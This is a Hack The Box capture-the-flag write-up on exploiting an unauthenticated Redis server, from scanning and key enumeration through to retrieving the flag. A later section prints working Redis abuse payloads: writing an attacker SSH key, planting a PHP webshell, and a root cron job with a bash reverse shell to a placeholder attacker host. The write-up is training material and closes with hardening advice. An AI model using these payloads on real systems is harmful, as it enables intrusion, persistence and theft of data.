# Redeemer — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.68.123  

---

## Summary

Redeemer is a very easy Linux machine from the HTB Starting Point track. It demonstrates the dangers of running **Redis** (Remote Dictionary Server) without authentication. Redis is an in-memory key-value database commonly used for caching, session management, and message brokering. When exposed on the network without a password, anyone can connect and read or modify all stored data. The flag is retrieved by simply connecting to the unprotected Redis instance and querying for stored keys.

---

## Attack Chain

```
Nmap Scan → Redis on port 6379 (no auth)
  → Connect with redis-cli
    → Enumerate keys → SELECT database → GET flag
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.68.123
```

| Port | Service | Version |
|------|---------|---------|
| 6379 | Redis | Redis 5.0.7 |

Redis runs on its default port with no authentication configured.

### Understanding Redis

Redis (Remote Dictionary Server) is an open-source, in-memory data structure store used as:
- **Database** — fast key-value storage
- **Cache** — session data, page caching
- **Message broker** — pub/sub messaging

It stores data as key-value pairs and supports multiple data structures: strings, lists, sets, hashes, and sorted sets.

**Security risk:** By default, Redis binds to all interfaces and has **no password**. If exposed to the network, anyone can connect and read/write data.

---

## Exploitation — Unauthenticated Redis Access

### Connect to Redis

```bash
redis-cli -h 10.129.68.123
```

No password is required. The connection succeeds immediately.

### Enumerate the Instance

```bash
# Server information
INFO server

# Check how many databases exist
INFO keyspace
```

The `INFO keyspace` command reveals which databases contain data:
```
# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

Database 0 (`db0`) has 4 keys.

### Select Database and List Keys

```bash
# Select database 0 (default, but explicit is better)
SELECT 0

# List all keys
KEYS *
```

Output:
```
1) "temp"
2) "stor"
3) "numb"
4) "flag"
```

### Retrieve the Flag

```bash
GET flag
```

---

## Useful Redis Commands Reference

| Command | Description |
|---------|-------------|
| `INFO` | Full server information |
| `INFO keyspace` | List databases with key counts |
| `INFO server` | Server version, OS, config file path |
| `SELECT <n>` | Switch to database number n |
| `KEYS *` | List all keys in current database |
| `GET <key>` | Get value of a string key |
| `TYPE <key>` | Check the data type of a key |
| `HGETALL <key>` | Get all fields of a hash key |
| `LRANGE <key> 0 -1` | Get all elements of a list key |
| `CONFIG GET *` | Dump all server configuration |
| `CONFIG GET requirepass` | Check if password is set |
| `CLIENT LIST` | List connected clients |
| `DBSIZE` | Number of keys in current database |

### Exploitation Beyond Data Theft

If Redis is writable, an attacker can also:

```bash
# Write SSH key (if Redis runs as a user with ~/.ssh/)
CONFIG SET dir /home/redis/.ssh
CONFIG SET dbfilename authorized_keys
SET sshkey "\n\nssh-rsa AAAA... attacker@box\n\n"
SAVE

# Write webshell (if web root is writable)
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET webshell "<?php system($_GET['cmd']); ?>"
SAVE

# Write cron job
CONFIG SET dir /var/spool/cron
CONFIG SET dbfilename root
SET cron "\n\n* * * * * /bin/bash -i >& /dev/tcp/ATTACKER/9001 0>&1\n\n"
SAVE
```

These techniques work when Redis runs with sufficient file system permissions.

---

## Flags

| Flag | Method |
|------|--------|
| flag | Unauthenticated Redis access → KEYS * → GET flag |

---

## Key Takeaways

- **Redis Default Configuration is Insecure** — Redis ships with no password and binds to all interfaces. Always configure `requirepass` and use `bind 127.0.0.1` in production
- **redis-cli** — The standard Redis command-line client. Connect with `redis-cli -h <target>` and use `INFO`, `KEYS *`, and `GET` to enumerate data
- **In-Memory Databases as Attack Vectors** — Redis, Memcached, and similar services often contain session tokens, cached credentials, API keys, and other sensitive data. They are high-value targets during enumeration
- **Beyond Data Theft** — Writable Redis instances can be weaponized to write SSH keys, webshells, or cron jobs for remote code execution. The `CONFIG SET dir` + `SAVE` technique is a classic Redis exploitation method
- **Port 6379** — When you see this port in an nmap scan, always try connecting with `redis-cli` without credentials. If `CONFIG GET requirepass` returns an empty string, the instance is completely open
